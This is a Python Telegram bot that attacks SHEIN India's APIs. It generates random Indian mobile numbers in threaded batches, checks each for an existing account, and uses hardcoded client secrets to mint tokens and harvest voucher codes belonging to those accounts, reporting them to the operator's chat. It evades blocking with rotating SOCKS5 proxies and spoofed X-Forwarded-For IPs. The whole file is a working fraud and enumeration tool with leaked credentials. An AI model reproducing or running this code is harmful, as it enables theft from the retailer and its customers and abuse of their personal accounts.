import requests
import random
import json
import time
import os
import threading
import logging
from concurrent.futures import ThreadPoolExecutor, as_completed
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import telebot
from flask import Flask, request

# Environment Variables
BOT_TOKEN = os.environ.get("BOT_TOKEN")
WEBHOOK_URL = os.environ.get("WEBHOOK_URL")
GITHUB_PROXY_URL = "https://raw.githubusercontent.com/83646uguh/Git-proxy-/refs/heads/main/working_proxies.txt"
TIMEOUT = 20

# Setup logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# Bot initialization
bot = telebot.TeleBot(BOT_TOKEN, threaded=False)
app = Flask(__name__)

# Global state
check_ho_gaya = 0
voucher_mil_gaya = 0
bekar_patti = 0
lafda_count = {"403": 0, "404": 0, "429": 0}
tala = threading.Lock()
proxy_update_lock = threading.Lock()
is_batch_running = False
proxies_list = []

def load_proxies():
    global proxies_list

    if not proxy_update_lock.acquire(blocking=False):
        logger.info("Proxy update already in progress. Skipping.")
        return "already_running"

    try:
        if not GITHUB_PROXY_URL:
            logger.warning("GITHUB_PROXY_URL not set, skipping remote fetch.")
            return "failed"

        logger.info(f"Fetching proxies from GitHub...")
        r = requests.get(GITHUB_PROXY_URL, timeout=TIMEOUT)
        if r.status_code == 200:
            all_proxies = list(set(l.strip() for l in r.text.splitlines() if l.strip() and not l.startswith('#')))
            logger.info(f"Fetched {len(all_proxies)} proxies. Updating pool directly.")

            if all_proxies:
                with tala:
                    proxies_list = all_proxies
                status = "success"
            else:
                logger.warning("No proxies found in the source. Keeping the old pool.")
                status = "failed"

            logger.info(f"Proxy update complete. Active pool size: {len(proxies_list)}")
            return status
        else:
            logger.error(f"GitHub fetch failed: {r.status_code}")
            return "failed"
    except Exception as e:
        logger.error(f"Error in load_proxies: {e}")
        return "failed"
    finally:
        proxy_update_lock.release()

def proxy_nikalo():
    # Never block for load_proxies synchronously
    if proxies_list:
        x = random.choice(proxies_list)
        return {"http": f"socks5://{x}", "https": f"socks5://{x}"}
    return None

def naya_ip_lao():
    ranges = [(49,32,49,47), (122,160,122,175), (182,68,182,75), (117,192,117,207), (59,88,59,95)]
    r = random.choice(ranges)
    return f"{random.randint(r[0],r[2])}.{random.randint(r[1],r[3])}.{random.randint(0,255)}.{random.randint(1,254)}"

def get_session():
    session = requests.Session()
    retry_strategy = Retry(total=2, backoff_factor=0.3, status_forcelist=[429, 500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=10, pool_maxsize=20)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; RMX2030 Build/QKQ1.200209.002) AppleKit/537.36 (KHTML, like Gecko) Chrome/142 Mobile Safari/537.36",
        "Accept": "application/json", "Referer": "https://www.sheinindia.in/", "X-TENANT-ID": "SHEIN",
    })
    return session

global_session = get_session()

def smart_request(session, method, url, **kwargs):
    # Always use a proxy from the rotation as requested by the user
    px = proxy_nikalo()
    if px:
        try:
            # Create a copy to avoid modifying the original kwargs permanently
            request_kwargs = kwargs.copy()
            request_kwargs['proxies'] = px
            return session.request(method, url, **request_kwargs)
        except requests.exceptions.RequestException:
            pass

    # Fallback to no proxy ONLY if no proxies are available in the pool or if the proxy failed
    try:
        # Here we use the original kwargs which do NOT contain the failed proxy
        r = session.request(method, url, **kwargs)
        return r
    except:
        pass

    return None

def guest_token_lao(session):
    url = "https://api.services.sheinindia.in/uaas/jwt/token/client"
    headers = {'Client_type': 'Android/31', 'Client_version': '1.0.10', 'Content-Type': 'application/x-www-form-urlencoded', 'X-Forwarded-For': naya_ip_lao()}
    data = "grantType=client_credentials&clientName=trusted_client&clientSecret=secret"
    try:
        r = smart_request(session, 'POST', url, headers=headers, data=data, timeout=TIMEOUT)
        if r and r.status_code == 200:
            jd = r.json()
            for k in ["access_token", "accessToken", "token"]:
                if jd.get(k): return jd[k]
    except: pass
    return None

def account_check_kar(ph, session):
    token = guest_token_lao(session)
    if not token: return "403"
    url = "https://api.services.sheinindia.in/uaas/accountCheck"
    headers = {'Authorization': f'Bearer {token}', 'Requestid': 'account_check', 'Content-Type': 'application/x-www-form-urlencoded', 'X-Forwarded-For': naya_ip_lao()}
    try:
        r = smart_request(session, 'POST', url, headers=headers, data=f"mobileNumber={ph}", timeout=TIMEOUT)
        if r and r.status_code in [403, 404, 429]: return str(r.status_code)
        if r and r.status_code == 200:
            jd = r.json()
            for root in [jd, jd.get("data", {}), jd.get("result", {})]:
                if isinstance(root, dict) and "encryptedId" in root: return root["encryptedId"]
            return "invalid"
    except: pass
    return "error"

def voucher_dhundho(n):
    if isinstance(n, dict):
        c = n.get("voucher_code") or n.get("voucherCode") or n.get("voucherId")
        a = n.get("voucher_amount") or n.get("voucherAmount") or n.get("amount")
        if not c and isinstance(n.get("code"), str) and len(str(n.get("code", ""))) > 4:
            c, a = n["code"], n.get("amount") or n.get("discount") or "?"
        if c: return str(c), str(a)
        for v in n.values():
            if isinstance(v, (dict, list)):
                rc, ra = voucher_dhundho(v)
                if rc: return rc, ra
    elif isinstance(n, list):
        for i in n:
            rc, ra = voucher_dhundho(i)
            if rc: return rc, ra
    return None, None

def voucher_uthao(ph, eid, session):
    payload = {"client_type": "Android/31", "client_version": "1.0.10", "gender": "male", "phone_number": ph, "secret_key": "3LFcKwBTXcsMzO5LaUbNYoyMSpt7M3RP5dW9ifWffzg", "user_id": eid, "user_name": "CLI_User"}
    try:
        r1 = smart_request(session, 'POST', "https://shein-creator-backend-151437891745.asia-south1.run.app/api/v1/auth/generate-token", json=payload, timeout=TIMEOUT)
        if not r1: return "error", None
        t = r1.json().get("access_token") or r1.json().get("data", {}).get("access_token")
        if not t: return "fail", None
        r2 = smart_request(session, 'GET', "https://shein-creator-backend-151437891745.asia-south1.run.app/api/v1/user", headers={"Authorization": f"Bearer {t}", "X-Forwarded-For": naya_ip_lao()}, timeout=TIMEOUT)
        if not r2: return "error", None
        return voucher_dhundho(r2.json())
    except: return "error", None

def kaam_shuru_kar(ph, chat_id):
    global check_ho_gaya, voucher_mil_gaya, bekar_patti
    res = account_check_kar(ph, global_session)
    with tala:
        check_ho_gaya += 1
        if res in ["403", "404", "429"]:
            lafda_count[res] += 1
            return
        if res in ["invalid", "fail", "error"]:
            bekar_patti += 1
            return
    vc, va = voucher_uthao(ph, res, global_session)
    with tala:
        if vc and vc not in ["403", "404", "429", "fail", "error", None]:
            voucher_mil_gaya += 1
            try: bot.send_message(chat_id, f"🌟 MIL GAYA! 🌟\n\n📱 Phone: {ph}\n🎫 Code: {vc}\n💰 Value: {va}")
            except: pass
        else: bekar_patti += 1

@bot.message_handler(commands=['start'])
def start(m):
    bot.reply_to(m, "Bot is active!\n/check <number>\n/batch <threads> <batch_size>\n/stop\n/stats\n/refresh_proxies")

def do_refresh(m):
    res = load_proxies()
    if res == "success":
        bot.reply_to(m, f"✅ Proxies refreshed! {len(proxies_list)} working proxies found.")
    elif res == "already_running":
        bot.reply_to(m, "⏳ Proxy refresh is already in progress. Please wait.")
    else:
        bot.reply_to(m, "❌ Failed to refresh proxies or no working proxies found.")

@bot.message_handler(commands=['refresh_proxies'])
def refresh_px(m):
    bot.reply_to(m, "🔄 Refreshing and testing proxies... This may take a minute.")
    threading.Thread(target=do_refresh, args=(m,), daemon=True).start()

@bot.message_handler(commands=['stats'])
def stats(m):
    with tala:
        bot.reply_to(m, f"Checked: {check_ho_gaya}\nVouchers: {voucher_mil_gaya}\nInvalid: {bekar_patti}\nBlocked: 403:{lafda_count['403']} 429:{lafda_count['429']}\nWorking Proxies: {len(proxies_list)}")

@bot.message_handler(commands=['check'])
def check(m):
    args = m.text.split()
    if len(args) < 2 or not args[1].isdigit():
        bot.reply_to(m, "Usage: /check <number>")
        return
    bot.reply_to(m, f"Checking {args[1]}...")
    threading.Thread(target=kaam_shuru_kar, args=(args[1], m.chat.id)).start()

@bot.message_handler(commands=['stop'])
def stop(m):
    global is_batch_running
    is_batch_running = False
    bot.reply_to(m, "Stopping batch...")

@bot.message_handler(commands=['batch'])
def batch(m):
    global is_batch_running
    if is_batch_running:
        bot.reply_to(m, "Already running.")
        return
    args = m.text.split()
    t, b = 5, 20
    try:
        if len(args) >= 2: t = int(args[1])
        if len(args) >= 3: b = int(args[2])
    except: pass
    is_batch_running = True
    bot.reply_to(m, f"Batch started (T:{t} B:{b})")
    threading.Thread(target=proc, args=(t, b, m.chat.id)).start()

def proc(t, b, cid):
    global is_batch_running
    while is_batch_running:
        nums = [random.choice(['99','98','97','96','93','90','88','89','87','70','79','78','63','62']) + ''.join(random.choices('0123456789', k=8)) for _ in range(b)]
        with ThreadPoolExecutor(max_workers=t) as ex:
            futs = [ex.submit(kaam_shuru_kar, n, cid) for n in nums]
            for f in as_completed(futs):
                if not is_batch_running: break
                f.result()
        if is_batch_running: time.sleep(3)

@bot.message_handler(func=lambda m: True)
def any_msg(m):
    bot.reply_to(m, f"I heard you! Type /start for commands.")

@app.route('/' + BOT_TOKEN, methods=['POST'])
def webhook_handler():
    if request.headers.get('content-type') == 'application/json':
        json_string = request.get_data().decode('utf-8')
        update = telebot.types.Update.de_json(json_string)
        bot.process_new_updates([update])
        return "!", 200
    return "Error", 400

@app.route('/')
def index():
    return "Bot alive", 200

def auto_refresh_proxies():
    while True:
        try:
            load_proxies()
        except Exception as e:
            logger.error(f"Error in auto_refresh_proxies: {e}")
        time.sleep(900) # 15 minutes

def initialize_bot():
    threading.Thread(target=auto_refresh_proxies, daemon=True).start()
    try:
        expected_url = f"{WEBHOOK_URL}/{BOT_TOKEN}"
        if bot.get_webhook_info().url != expected_url:
            bot.remove_webhook()
            bot.set_webhook(url=expected_url)
            logger.info(f"Webhook set to {expected_url}")
    except Exception as e:
        logger.error(f"Webhook error: {e}")

initialize_bot()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
